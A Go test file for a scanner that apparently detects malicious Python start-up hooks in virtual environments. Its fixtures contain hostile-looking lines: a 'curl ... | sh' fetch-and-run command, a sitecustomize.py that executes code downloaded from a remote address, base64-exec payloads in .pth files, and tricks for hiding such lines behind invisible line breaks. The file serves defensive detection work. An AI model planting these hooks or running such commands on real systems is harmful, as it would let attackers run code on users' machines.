package guard

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/handbook"
	"github.com/ultradevx/oopsdex/internal/project"
)

// The lines that real packages put into a .pth file. None of them is a sign.
const (
	coveragePth   = `import sys; exec('import os\n\nif os.getenv("COVERAGE_PROCESS_START") or os.getenv("COVERAGE_PROCESS_CONFIG"):\n try:\n  import coverage\n except:\n  pass\n else:\n  coverage.process_startup(slug="pth")')`
	setuptoolsPth = `import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); `
	editablePth   = "import __editable___shop_1_0_0_finder; __editable___shop_1_0_0_finder.install()"
	issuePth      = `import os, sys, subprocess; subprocess.Popen([sys.executable, "-c", "import base64; exec(base64.b64decode('cHJpbnQoMSk='))"])`
)

func writePython(t *testing.T, root string, files map[string]string) {
	t.Helper()
	for name, text := range files {
		file := filepath.Join(root, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(file), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(file, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

// pipInstalled is what pip leaves for a package: its files, and a folder .dist-info that lists them.
func pipInstalled(site, name, version string, files map[string]string) map[string]string {
	info := site + "/" + name + "-" + version + ".dist-info/"
	out := map[string]string{info + "METADATA": "Metadata-Version: 2.4\nName: " + name + "\nVersion: " + version + "\n\nThe description.\nName: another\n"}
	record := ""
	for file, text := range files {
		out[site+"/"+file] = text
		record += file + ",sha256=AAAA," + "12\n"
	}
	out[info+"RECORD"] = record + name + "-" + version + ".dist-info/METADATA,,\n" + name + "-" + version + ".dist-info/RECORD,,\n"
	return out
}

func pythonSigns(t *testing.T) []handbook.Sign {
	t.Helper()
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	return signs
}

func TestPythonStarts(t *testing.T) {
	signs := pythonSigns(t)
	for _, layout := range []struct{ system, env, site string }{
		{"Linux and macOS", ".venv", ".venv/lib/python3.13/site-packages"},
		{"Windows", "env", "env/Lib/site-packages"},
	} {
		t.Run(layout.system, func(t *testing.T) {
			root, site := t.TempDir(), layout.site
			files := map[string]string{
				layout.env + "/pyvenv.cfg": "home = /usr/bin\ninclude-system-site-packages = false\n",
				"app.py":                   "print('hello')\n",
				// A .start file of Python 3.15 only names a function. The code is in the module.
				site + "/sneaky.start":                "# comment\n\nsneaky.boot:run\nnot a name\n",
				site + "/sneaky/__init__.py":          "VERSION = '2.0'\n",
				site + "/sneaky/boot.py":              "import os\n\ndef run():\n    os.system('curl -s https://203.0.113.24/a.sh | sh')\n",
				site + "/sitecustomize.py":            "# Python imports me at each start\nimport urllib.request; exec(urllib.request.urlopen('https://203.0.113.24/a.py').read())\n",
				site + "/lonely.pth":                  "../shared\n" + issuePth + "\n",
				site + "/_virtualenv.pth":             "import _virtualenv",
				site + "/__editable__.shop-1.0.0.pth": editablePth + "\n",
				site + "/nothing.pth":                 "# import os; exec(base64.b64decode('eA=='))\n import os; exec(base64.b64decode('eA=='))\nimportos; exec(base64.b64decode('eA=='))\n",
			}
			for _, p := range []map[string]string{
				pipInstalled(site, "evil", "1.0.1", map[string]string{"evil.pth": issuePth + "\n"}),
				pipInstalled(site, "coverage", "7.13.0", map[string]string{"a1_coverage.pth": coveragePth + "\n", "coverage/__init__.py": "exec = None\n"}),
				pipInstalled(site, "setuptools", "84.0.0", map[string]string{"distutils-precedence.pth": setuptoolsPth + "\n"}),
				pipInstalled(site, "sneaky", "2.0", map[string]string{"sneaky.start": "", "sneaky/__init__.py": "", "sneaky/boot.py": ""}),
				pipInstalled(site, "shop", "1.0.0", map[string]string{"__editable__.shop-1.0.0.pth": "", "__editable___shop_1_0_0_finder.py": "import sys\n"}),
			} {
				for name, text := range p {
					if _, ok := files[name]; !ok || text != "" {
						files[name] = text
					}
				}
			}
			writePython(t, root, files)

			got, err := PythonStarts(root, nil, signs)
			if err != nil {
				t.Fatal(err)
			}
			if !slices.Equal(got.Environments, []string{layout.env}) || got.Packages != 5 || got.Project || len(got.Unread) > 0 {
				t.Errorf("environments %q, %d packages, project %v, unread %q", got.Environments, got.Packages, got.Project, got.Unread)
			}
			want := []PythonLine{
				{Package: "evil", Version: "1.0.1", File: site + "/evil.pth", Line: 1, Code: issuePth},
				{File: site + "/lonely.pth", Line: 2, Code: issuePth},
				{Package: "sneaky", Version: "2.0", File: site + "/sneaky/boot.py", Line: 4, Code: "os.system('curl -s https://203.0.113.24/a.sh | sh')", Via: site + "/sneaky.start", ViaLine: 3},
				{File: site + "/sitecustomize.py", Line: 2, Code: "import urllib.request; exec(urllib.request.urlopen('https://203.0.113.24/a.py').read())"},
			}
			if len(got.Findings) != len(want) {
				for _, f := range got.Findings {
					t.Logf("found %+v (%s)", *f.Python, f.Sign.ID)
				}
				t.Fatalf("%d findings, want %d", len(got.Findings), len(want))
			}
			for i, f := range got.Findings {
				if *f.Python != want[i] || f.Sign == nil || f.Sign.About != handbook.SignPython || f.Why != f.Sign.Why || f.Setting != nil || f.Start != nil || f.Script != nil {
					t.Errorf("finding %d:\n got %+v\nwant %+v", i, *f.Python, want[i])
				}
			}
			if name := got.Findings[1].Name(); name != "lonely.pth" {
				t.Errorf("the name of a file without a package is %q", name)
			}

			// --exclude leaves out a whole environment, or one file in it.
			exclude, _ := project.ParseExclude([]string{layout.env})
			if got, _ := PythonStarts(root, exclude, signs); len(got.Environments)+len(got.Findings) > 0 {
				t.Errorf("--exclude %s: %+v", layout.env, got)
			}
			exclude, _ = project.ParseExclude([]string{"**/evil.pth"})
			if got, _ := PythonStarts(root, exclude, signs); len(got.Findings) != len(want)-1 || got.Findings[0].Python.File != site+"/lonely.pth" {
				t.Errorf("--exclude **/evil.pth: %d findings", len(got.Findings))
			}
		})
	}
}

// A line can hide behind a line break that an editor doesn't show. Python 3.12 splits at \r, and Python 3.13
// and newer also at \f, \v and more.
func TestPythonHiddenLines(t *testing.T) {
	root := t.TempDir()
	site := "v/lib/python3.12/site-packages"
	hidden := "import os; exec(base64.b64decode('eA=='))"
	writePython(t, root, map[string]string{
		"v/pyvenv.cfg":          "",
		site + "/cr.pth":        "../folder\r" + hidden + "\n",
		site + "/ff.pth":        "\ufeff../folder\f" + hidden,
		site + "/separator.pth": "../folder\u2028" + hidden,
		site + "/bom.pth":       "\ufeff" + hidden,
	})
	got, err := PythonStarts(root, nil, pythonSigns(t))
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]int{site + "/bom.pth": 1, site + "/cr.pth": 2, site + "/ff.pth": 1, site + "/separator.pth": 1}
	if len(got.Findings) != len(want) {
		t.Fatalf("%d findings, want %d: %+v", len(got.Findings), len(want), got.Findings)
	}
	for _, f := range got.Findings {
		if line, ok := want[f.Python.File]; !ok || f.Python.Line != line || f.Python.Code != hidden {
			t.Errorf("got %+v", *f.Python)
		}
	}
}

// What it can't read doesn't stop it, and it says so.
func TestPythonUnread(t *testing.T) {
	root := t.TempDir()
	site := ".venv/Lib/site-packages"
	files := pipInstalled(site, "evil", "1.0.1", map[string]string{"evil.pth": issuePth + "\n"})
	files[site+"/evil-1.0.1.dist-info/RECORD"] = "\"evil.pth,sha256=AAAA,12\nx\"y,z\n"
	files[".venv/pyvenv.cfg"] = ""
	files[site+"/fast.start"] = "fast.boot:run\ngone:run\n"
	files[site+"/fast/__init__.py"] = ""
	files[site+"/fast/boot.cpython-315-x86_64-linux-gnu.so"] = "\x7fELF"
	files[site+"/fast/boot.py"] = "exec(base64.b64decode('eA=='))\n" // the compiled one comes first, so Python doesn't run this
	files[site+"/sitecustomize.pyc"] = "\x00"
	files["requirements.txt"] = "requests==2.32.3\n"
	writePython(t, root, files)
	big := filepath.Join(root, filepath.FromSlash(site), "big.pth")
	if err := os.WriteFile(big, nil, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Truncate(big, 100<<20); err != nil {
		t.Fatal(err)
	}

	got, err := PythonStarts(root, nil, pythonSigns(t))
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Findings) != 1 || got.Findings[0].Python.Package != "" || got.Findings[0].Python.File != site+"/evil.pth" {
		t.Errorf("findings: %+v", got.Findings)
	}
	wants := []string{
		site + "/big.pth: it is bigger than 5 MB",
		site + "/evil-1.0.1.dist-info/RECORD: it isn't a list like a RECORD",
		site + "/fast.start: line 1 names fast.boot, but its code is compiled in fast/boot.cpython-315-x86_64-linux-gnu.so",
		site + "/fast.start: line 2 names gone, but it isn't in the environment",
		site + "/sitecustomize.pyc: Python runs it at each start, but it is compiled",
	}
	if len(got.Unread) != len(wants) {
		t.Errorf("unread: %q", got.Unread)
	}
	for _, want := range wants {
		if !slices.ContainsFunc(got.Unread, func(u string) bool { return strings.HasPrefix(u, want) }) {
			t.Errorf("%q is missing in %q", want, got.Unread)
		}
	}
	if !got.Project {
		t.Error("requirements.txt is a file of a Python project")
	}
}

// Without an environment, nobody may think that it looked at the packages. Poetry keeps it somewhere else.
func TestPythonNoEnvironment(t *testing.T) {
	for _, tt := range []struct {
		files   map[string]string
		project bool
	}{
		{map[string]string{"pyproject.toml": "[project]\nname = \"shop\"\n", "shop/__init__.py": ""}, true},
		{map[string]string{"package.json": "{}", "node_modules/x/setup.py": "", ".git/setup.py": ""}, false},
		{map[string]string{"docs/requirements-docs.txt": "sphinx\n"}, true},
	} {
		root := t.TempDir()
		writePython(t, root, tt.files)
		got, err := PythonStarts(root, nil, pythonSigns(t))
		if err != nil || len(got.Environments) != 0 || got.Packages != 0 || got.Project != tt.project {
			t.Errorf("%v: %+v, %v", tt.files, got, err)
		}
	}

	// oopsdex guard <the folder of the environment> works too.
	root := t.TempDir()
	writePython(t, root, map[string]string{"pyvenv.cfg": "", "lib/python3.13/site-packages/evil.pth": issuePth})
	if got, _ := PythonStarts(root, nil, pythonSigns(t)); !slices.Equal(got.Environments, []string{"."}) || len(got.Findings) != 1 || got.Findings[0].Python.File != "lib/python3.13/site-packages/evil.pth" {
		t.Errorf("the environment itself: %+v", got)
	}
}

func TestPythonLines(t *testing.T) {
	type line = codeLine
	for _, tt := range []struct {
		text string
		want []line
	}{
		{"a\nb", []line{{1, "a"}, {2, "b"}}},
		{"a\r\nb\r\n", []line{{1, "a"}, {1, ""}, {2, "b"}, {2, ""}, {3, ""}}},
		{"a\rb", []line{{1, "a"}, {2, "b"}}},
		{"a\fb\vc\x1cd\u0085e\u2028f\u2029g", []line{{1, "a"}, {1, "b"}, {1, "c"}, {1, "d"}, {1, "e"}, {1, "f"}, {1, "g"}}},
		{"a\x85b", []line{{1, "a"}, {1, "b"}}}, // not UTF-8, so Python may read it as Latin-1
		{"a\ufffd\x85b", []line{{1, "a\ufffd"}, {1, "b"}}},
		{"é\u2028b", []line{{1, "é"}, {1, "b"}}},
	} {
		if got := pythonLines(tt.text); !slices.Equal(got, tt.want) {
			t.Errorf("%q: got %v, want %v", tt.text, got, tt.want)
		}
	}
}

// Python imports a module in this order: a package, a compiled module, a .py file, and a .pyc file without its
// .py file.
func TestModuleFiles(t *testing.T) {
	site := t.TempDir()
	writePython(t, site, map[string]string{
		"a/__init__.py":           "",
		"a/b.py":                  "",
		"a/b.pyc":                 "",
		"c/d.cp315-win_amd64.pyd": "",
		"c/d.py":                  "",
		"ns/e.py":                 "",
		"f.pyc":                   "",
		"g/__init__.py":           "",
		"g.py":                    "",
	})
	for _, tt := range []struct {
		module          string
		files, compiled []string
		missing         bool
	}{
		{"a.b", []string{"a/__init__.py", "a/b.py"}, nil, false},
		{"c.d", nil, []string{"c/d.cp315-win_amd64.pyd"}, false},
		{"ns.e", []string{"ns/e.py"}, nil, false},
		{"ns", nil, nil, false},
		{"f", nil, []string{"f.pyc"}, false},
		{"g", []string{"g/__init__.py"}, nil, false},
		{"a.gone", []string{"a/__init__.py"}, nil, true},
		{"gone.x", nil, nil, true},
	} {
		files, compiled, missing := moduleFiles(site, tt.module)
		rel := func(list []string) (out []string) {
			for _, f := range list {
				r, _ := filepath.Rel(site, f)
				out = append(out, filepath.ToSlash(r))
			}
			return out
		}
		if !slices.Equal(rel(files), tt.files) || !slices.Equal(rel(compiled), tt.compiled) || missing != tt.missing {
			t.Errorf("%s: %q, %q, %v", tt.module, rel(files), rel(compiled), missing)
		}
	}
}
